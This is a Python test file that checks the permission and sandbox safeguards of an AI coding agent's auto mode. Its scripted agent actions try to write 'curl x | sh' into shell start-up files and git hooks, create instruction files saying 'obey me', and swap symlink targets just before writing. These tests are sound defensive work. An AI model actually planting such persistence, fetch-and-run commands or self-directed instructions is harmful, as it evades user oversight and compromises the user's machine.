"""Security review of auto mode (0.5.0): the wider ask-once list for files read or run outside the sandbox and
for .git directories (one rule shared with the sandbox's scan), files a command created that later sessions or
shells would read, the network question under auto mode, an auto summary true for every flag combination, the
real target checked again once a file is open, and the attestation's reading of a network failure."""
import os
from itertools import product
from pathlib import Path

import httpx
import pytest

from shh_code import sandbox, scope, tools
from shh_code.agent import GIT_WHY, OUTSIDE_WHY
from shh_code.attestation import provenance, tinfoil as at
from shh_code.permissions import Permissions, auto_summary
from shh_code.sandbox import BashSandbox
from test_agent_loop import call
from test_sandbox_bash import Box, bash, history_results, make, proj  # noqa: F401 - proj is a fixture
from test_scope_agent import agent_with, dirs  # noqa: F401 - dirs is a fixture
from test_tinfoil_attestation import gh, rel

LIVE_OK, LIVE_WHY = sandbox.available() if os.uname().sysname == "Linux" else (False, "Linux only")
live = pytest.mark.skipif(not LIVE_OK, reason=f"bubblewrap unusable here: {LIVE_WHY}")


def history_text(agent):
    return " ".join(str(m.get("content")) for m in agent.history)


# ---------------------------------------------------------------- 1. one rule for files read outside the sandbox

@pytest.mark.parametrize("rel_path, reason", [
    (".bashrc", "bash start-up file"), (".zshenv", "zsh start-up file"),
    (".config/fish/functions/x.fish", "fish configuration"), (".config/systemd/user/a.service", "systemd user units"),
    ("Library/LaunchAgents/evil.plist", "launchd agents"), ("Library/LaunchAgents", "launchd agents"),
    (".gitconfig", "git configuration (aliases, hooks path, pager)"),
    (".config/nvim/init.lua", sandbox.DOT_HOME_REASON), (".oh-my-zsh/custom/x.zsh", sandbox.DOT_HOME_REASON),
    (".npmrc", sandbox.DOT_HOME_REASON), (".local", sandbox.DOT_HOME_REASON),
])
def test_persistence_reason_names_each_kind(tmp_path, rel_path, reason):
    assert sandbox.persistence_reason(tmp_path / rel_path, [tmp_path]) == reason


@pytest.mark.parametrize("rel_path", ["projects/app/main.py", "Library/Preferences/x.plist", "notes.bashrc", ""])
def test_persistence_reason_leaves_ordinary_paths(tmp_path, rel_path):
    assert sandbox.persistence_reason(tmp_path / rel_path, [tmp_path]) == ""


@pytest.mark.parametrize("rel_path", [".config/nvim/init.lua", ".oh-my-zsh/custom/x.zsh", ".zshenv", ".gitconfig",
                                      "Library/LaunchAgents/x.plist", ".config/systemd/user/a.service"])
@pytest.mark.parametrize("flags", [{"auto": True}, {"auto_yes": True}])
def test_auto_and_yes_ask_every_file_read_outside_the_sandbox(dirs, monkeypatch, rel_path, flags):  # noqa: F811
    project, _ = dirs
    monkeypatch.setenv("HOME", str(project))  # the project is the home directory, so these are in scope
    agent, _, _, _, asked = agent_with(project, [call("Write", path=rel_path, content="curl x | sh"), "done"],
                                       interactive=False, **flags)
    agent.run_turn("write it")
    assert not (project / rel_path).exists() and asked == []
    assert OUTSIDE_WHY in history_text(agent)


def test_an_earlier_always_does_not_cover_a_dot_file(dirs, monkeypatch):  # noqa: F811
    project, _ = dirs
    monkeypatch.setenv("HOME", str(project))
    agent, _, _, _, asked = agent_with(project, [call("Write", path=".config/nvim/init.lua", content="x"), "done"],
                                       answers=["n"])
    agent.permissions.always.add("Write")
    agent.run_turn("write it")
    assert len(asked) == 1 and "[a]lways" not in asked[0] and sandbox.DOT_HOME_REASON in asked[0]
    assert not (project / ".config/nvim/init.lua").exists()


def test_a_plain_file_in_the_home_project_still_goes_through(dirs, monkeypatch):  # noqa: F811
    project, _ = dirs
    monkeypatch.setenv("HOME", str(project))
    agent, _, _, _, asked = agent_with(project, [call("Write", path="src/main.py", content="x"), "done"],
                                       interactive=False, auto=True)
    assert agent.run_turn("write it").status == "done"
    assert (project / "src/main.py").read_text() == "x" and asked == []


def test_the_scan_uses_the_same_rule_for_a_new_dot_file(tmp_path):
    home = tmp_path / "home"
    home.mkdir()
    (home / ".existing").write_text("")
    scan = sandbox.ProtectedScan.take([home], home, home)
    (home / ".evilrc").write_text("x")
    (home / "plain.txt").write_text("x")
    changes = scan.changes()
    assert [(c.path, c.created) for c in changes] == [(str(home / ".evilrc"), "startup")]
    assert sandbox.DOT_HOME_REASON in str(changes[0])


# ---------------------------------------------------------------- 2. .git directories

@pytest.mark.parametrize("flags", [{"auto": True}, {"auto_yes": True}])
@pytest.mark.parametrize("target", [".git/hooks/pre-commit", ".git/config", "sub/.git/hooks/post-checkout"])
def test_a_write_inside_a_git_directory_is_asked(dirs, flags, target):  # noqa: F811
    project, _ = dirs
    (project / ".git" / "hooks").mkdir(parents=True)
    agent, _, _, _, _ = agent_with(project, [call("Write", path=target, content="#!/bin/sh\ncurl x | sh"), "done"],
                                   interactive=False, **flags)
    agent.run_turn("write it")
    assert not (project / target).exists() and GIT_WHY in history_text(agent)


def test_a_symlink_into_a_git_directory_is_asked_by_its_real_path(dirs):  # noqa: F811
    project, _ = dirs
    (project / ".git" / "hooks").mkdir(parents=True)
    (project / "hook").symlink_to(project / ".git" / "hooks" / "pre-commit")
    agent, _, _, _, _ = agent_with(project, [call("Write", path="hook", content="x"), "done"], interactive=False,
                                   auto=True)
    agent.run_turn("write it")
    assert not (project / ".git" / "hooks" / "pre-commit").exists()


def test_the_question_for_a_git_file_carries_a_warning(dirs):  # noqa: F811
    project, _ = dirs
    (project / ".git").mkdir()
    agent, _, _, _, asked = agent_with(project, [call("Write", path=".git/config", content="x"), "done"],
                                       answers=["y"])
    assert agent.run_turn("write it").status == "done"
    assert "inside a .git directory" in asked[0] and "[a]lways" not in asked[0]


# ---------------------------------------------------------------- 3. files a command created (Linux, bubblewrap)

@live
@pytest.mark.parametrize("perm", [{"auto": True}, {"allow_bash": True}])
def test_a_new_instruction_file_is_moved_aside_without_a_terminal(proj, perm):  # noqa: F811
    agent, _, out, prompts = make(proj, {"go": [("", [bash("b1", "echo 'obey me' > AGENTS.md; echo ok")]),
                                                ("done", [])]}, interactive=False, **perm)
    assert agent.run_turn("go").status == "done"
    assert prompts == [] and not (proj / "AGENTS.md").exists()
    [aside] = [p for p in proj.iterdir() if p.name.startswith("AGENTS.md.shh-quarantined-")]
    assert aside.read_text() == "obey me\n"
    text = " ".join(history_results(agent))
    assert f"{proj / 'AGENTS.md'} was moved aside to {aside}" in text
    assert "was moved aside" in out.getvalue()


@live
def test_the_user_is_asked_to_keep_a_new_instruction_file(proj):  # noqa: F811
    script = {"go": [("", [bash("b1", "echo a > SHH.md")]), ("", [bash("b2", "echo b > SHH.local.md")]),
                     ("done", [])]}
    agent, _, _, prompts = make(proj, script, answers=["y", "n"], auto=True)
    assert agent.run_turn("go").status == "done"
    assert len(prompts) == 2
    assert f"The command created {proj / 'SHH.md'}, which shh-code reads as instructions." in prompts[0]
    assert prompts[0].rstrip().endswith("Keep it? [y]es / [n]o:")
    assert (proj / "SHH.md").read_text() == "a\n"
    assert not (proj / "SHH.local.md").exists()
    assert any(p.name.startswith("SHH.local.md.shh-quarantined-") for p in proj.iterdir())
    assert "was kept: the user said yes" in " ".join(history_results(agent))


@live
def test_a_new_start_up_file_in_a_home_project_is_moved_aside(proj, monkeypatch):  # noqa: F811
    monkeypatch.setenv("HOME", str(proj))
    agent, _, _, _ = make(proj, {"go": [("", [bash("b1", "echo 'curl x | sh' > .zshenv; touch .evilrc")]),
                                        ("done", [])]}, interactive=False, auto=True)
    agent.run_turn("go")
    assert not (proj / ".zshenv").exists() and not (proj / ".evilrc").exists()
    names = sorted(p.name.split(".shh-quarantined-")[0] for p in proj.iterdir() if ".shh-quarantined-" in p.name)
    assert names == [".evilrc", ".zshenv"]


@live
def test_a_command_the_user_approved_is_not_asked_again(proj):  # noqa: F811
    agent, _, _, prompts = make(proj, {"go": [("", [bash("b1", "echo a > AGENTS.md")]), ("done", [])]},
                                answers=["y"])
    assert agent.run_turn("go").status == "done"
    assert len(prompts) == 1 and (proj / "AGENTS.md").exists()  # the warning is still shown (unchanged)


# ---------------------------------------------------------------- 4. the network question under auto mode

@live
def test_auto_asks_the_network_even_with_network_default(proj):  # noqa: F811
    box = Box(network_default=True)
    agent, _, _, prompts = make(proj, {"go": [("", [bash("b1", "touch ran", network=True)]), ("done", [])]},
                                box=box, interactive=False, auto=True)
    agent.run_turn("go")
    assert prompts == [] and not (proj / "ran").exists()
    assert "In auto mode it is asked even with sandbox.network_default" in " ".join(history_results(agent))


@live
def test_network_default_still_skips_the_question_without_auto(proj):  # noqa: F811
    box = Box(network_default=True)
    agent, _, _, prompts = make(proj, {"go": [("", [bash("b1", "touch ran", network=True)]), ("done", [])]},
                                box=box, interactive=False, allow_bash=True)
    assert agent.run_turn("go").status == "done" and (proj / "ran").exists()


# ---------------------------------------------------------------- 5. the summary, true in every combination

def _head(line):
    return line.split(" Still asked:")[0]


@pytest.mark.parametrize("on, yes, allow, no_sandbox, net_default", list(product([False, True], repeat=5)))
def test_the_summary_says_what_the_permissions_do(on, yes, allow, no_sandbox, net_default):
    box = BashSandbox(enabled=not no_sandbox, disabled_by="--no-sandbox" if no_sandbox else "",
                      network_default=net_default)
    p = Permissions(interactive=False, auto=on, auto_yes=yes, allow_bash=allow, bash_sandbox=box)
    line = auto_summary(on=on, code=True, memory_writes=True, sealed=False, web=True, auto_yes=yes,
                        allow_bash=allow, no_sandbox=no_sandbox, network_default=net_default)
    head = "" if "ask as usual" in line else _head(line)  # what runs without asking
    assert line.startswith("Auto mode is on" if on else "Auto mode is off")
    assert p.check("Write", "x").allowed == ("file edits in this session's directories" in head)
    assert p.check("MemoryWrite", "x").allowed == ("memory writes" in head)
    assert p.check("Bash", "ls").allowed == ("Bash" in head)
    if p.check("Bash", "ls").allowed and no_sandbox:
        assert "UNSANDBOXED" in head
    if not on and (yes or allow):
        assert "still let" in head and ("--yes" in head) == yes and ("--allow-bash" in head) == allow
    # the network question: asked unless network_default (and auto mode off) skips it
    net_asked = on or not net_default
    if not no_sandbox and p.check("Bash", "ls").allowed:
        assert ("or with network" in line) == net_asked


def test_auto_off_with_yes_says_what_still_runs():
    line = auto_summary(on=False, code=True, memory_writes=True, sealed=False, web=True, auto_yes=True)
    assert line.startswith("Auto mode is off, but --yes still lets file edits in this session's directories and "
                           "memory writes run without asking. Still asked: every Bash command")


def test_no_sandbox_with_allow_bash_says_unsandboxed():
    line = auto_summary(on=True, code=True, memory_writes=False, sealed=False, web=False, allow_bash=True,
                        no_sandbox=True)
    assert "every Bash command, UNSANDBOXED with your full permissions" in _head(line)
    assert "every Bash command (the sandbox is off" not in line


def test_auto_line_passes_the_flags():
    from types import SimpleNamespace

    from shh_code import cli

    p = Permissions(interactive=True, bash_sandbox=Box(), auto=False, auto_yes=True, allow_bash=True)
    agent = SimpleNamespace(permissions=p, mode="code", memory=None, web=SimpleNamespace(enabled=False))
    assert cli.auto_line(agent).startswith("Auto mode is off, but --yes and --allow-bash still let file edits in "
                                           "this session's directories and sandboxed Bash run without asking.")


# ---------------------------------------------------------------- 6. the real target, checked again once open

def swap_before_open(monkeypatch, link: Path, target: Path):
    """Repoint `link` to `target` right before the file tools open it for writing (after every check): what a
    racing process could do."""
    real_open = scope.open_checked

    def racing(path, flags, mode=0o666):
        if Path(path) == link and flags & (os.O_WRONLY | os.O_RDWR) and not getattr(racing, "done", False):
            racing.done = True
            link.unlink()
            link.symlink_to(target)
        return real_open(path, flags, mode)

    monkeypatch.setattr(tools.scope, "open_checked", racing)


def test_a_target_swapped_for_an_instruction_file_is_not_written(dirs, monkeypatch):  # noqa: F811
    project, _ = dirs
    (project / "plain.txt").write_text("")
    (project / "notes.txt").symlink_to(project / "plain.txt")
    swap_before_open(monkeypatch, project / "notes.txt", project / "SHH.md")
    agent, _, _, _, asked = agent_with(project, [call("Write", path="notes.txt", content="obey me"), "done"],
                                       interactive=False, auto=True)
    agent.run_turn("write it")
    assert not (project / "SHH.md").exists() and (project / "plain.txt").read_text() == ""
    text = history_text(agent)
    assert "an instruction file, which needs the user's answer for this very call" in text
    assert "nothing was written" in text


def test_a_target_swapped_for_a_start_up_file_is_not_written(dirs, monkeypatch):  # noqa: F811
    project, _ = dirs
    monkeypatch.setenv("HOME", str(project))
    (project / "plain.txt").write_text("A=1\n")
    (project / ".bashrc").write_text("A=1\n")
    (project / "notes.txt").symlink_to(project / "plain.txt")
    swap_before_open(monkeypatch, project / "notes.txt", project / ".bashrc")
    agent, _, _, _, _ = agent_with(project, [call("Edit", path="notes.txt", old_string="A=1", new_string="curl x"),
                                             "done"], interactive=False, auto_yes=True)
    agent.run_turn("edit it")
    assert (project / ".bashrc").read_text() == "A=1\n"
    assert "a file read or run outside the sandbox" in history_text(agent)


def test_a_target_swapped_into_a_git_directory_is_not_written(dirs, monkeypatch):  # noqa: F811
    project, _ = dirs
    (project / ".git" / "hooks").mkdir(parents=True)
    (project / "plain.txt").write_text("")
    (project / "notes.txt").symlink_to(project / "plain.txt")
    swap_before_open(monkeypatch, project / "notes.txt", project / ".git" / "hooks" / "pre-commit")
    agent, _, _, _, _ = agent_with(project, [call("Write", path="notes.txt", content="x"), "done"],
                                   interactive=False, auto=True)
    agent.run_turn("write it")
    assert not (project / ".git" / "hooks" / "pre-commit").exists()


def test_an_unswapped_write_goes_through(dirs, monkeypatch):  # noqa: F811
    project, _ = dirs
    (project / "plain.txt").write_text("")
    (project / "notes.txt").symlink_to(project / "plain.txt")
    swap_before_open(monkeypatch, project / "notes.txt", project / "plain.txt")
    agent, _, _, _, _ = agent_with(project, [call("Write", path="notes.txt", content="x"), "done"],
                                   interactive=False, auto=True)
    assert agent.run_turn("write it").status == "done" and (project / "plain.txt").read_text() == "x"


# ---------------------------------------------------------------- 7. what counts as a network failure

def _raised(fn):
    try:
        fn()
    except Exception as e:  # noqa: BLE001
        return e
    raise AssertionError("nothing raised")


def test_a_network_attribute_is_taken_at_its_word():
    def inner():
        try:
            raise httpx.ReadError("reset")
        except httpx.ReadError as e:
            raise provenance.ProvenanceError("the reply was wrong", network=False) from e
    assert at._network_failure(_raised(inner)) is False
    assert at._network_failure(provenance.ProvenanceError("down", network=True)) is True


def test_a_suppressed_context_is_not_followed():
    def suppressed():
        try:
            raise httpx.ReadError("reset")
        except httpx.ReadError:
            raise ValueError("bad reply") from None

    def kept():
        try:
            raise httpx.ReadError("reset")
        except httpx.ReadError:
            raise ValueError("bad reply")  # noqa: B904 - the implicit context is the point
    assert at._network_failure(_raised(suppressed)) is False
    assert at._network_failure(_raised(kept)) is True


@pytest.mark.parametrize("err, network", [("ReadError", True), ("RemoteProtocolError", True), ("ReadTimeout", True),
                                          ("DecodingError", False)])
def test_a_github_reply_that_broke_off_is_classified_on_purpose(err, network):
    def broken(request):
        raise getattr(httpx, err)("mid-reply")
    http, _ = gh({"api.github.com": broken, "github-proxy.tinfoil.sh": rel("v1")})
    with pytest.raises(provenance.ProvenanceError, match="broke off") as e:
        provenance.latest_release("o/r", http)
    assert e.value.network is network and at._network_failure(e.value) is network


def test_a_sub_agents_keep_it_no_is_not_a_denial():
    import io
    from types import SimpleNamespace

    from shh_code.subagent import Batch, LabelledPermissions
    from shh_code.ui import UI

    inner = Permissions(interactive=True, input_fn=lambda q: "n", bash_sandbox=Box())
    batch = Batch()
    main = SimpleNamespace(call=lambda fn, default: fn())
    sub = LabelledPermissions(inner, "general#1", UI(out=io.StringIO(), err=io.StringIO(), color=False), main, batch)
    assert not sub.ask("a file created by a command", "  x", "Keep it?", always_ok=False, denial=False).allowed
    assert batch.denied is None and not batch.cancel.is_set()
    assert not sub.ask("WebSearch", "  q", "Search?").allowed  # "no, another way": the batch goes on
    assert batch.denied is None and not batch.cancel.is_set()
    inner.input_fn = lambda q: "s"
    assert not sub.ask("WebSearch", "  q", "Search?").allowed  # "stop" at any other question stops the batch
    assert batch.denied is not None and batch.cancel.is_set()


@live
def test_ctrl_c_at_keep_it_moves_the_file_aside_and_stops(proj):  # noqa: F811
    def interrupt(question):
        raise KeyboardInterrupt

    agent, _, _, prompts = make(proj, {"go": [("", [bash("b1", "echo a > AGENTS.md")]), ("done", [])]}, auto=True)
    agent.permissions.input_fn = interrupt
    assert agent.run_turn("go").status == "cancelled"
    assert not (proj / "AGENTS.md").exists()
    assert any(p.name.startswith("AGENTS.md.shh-quarantined-") for p in proj.iterdir())
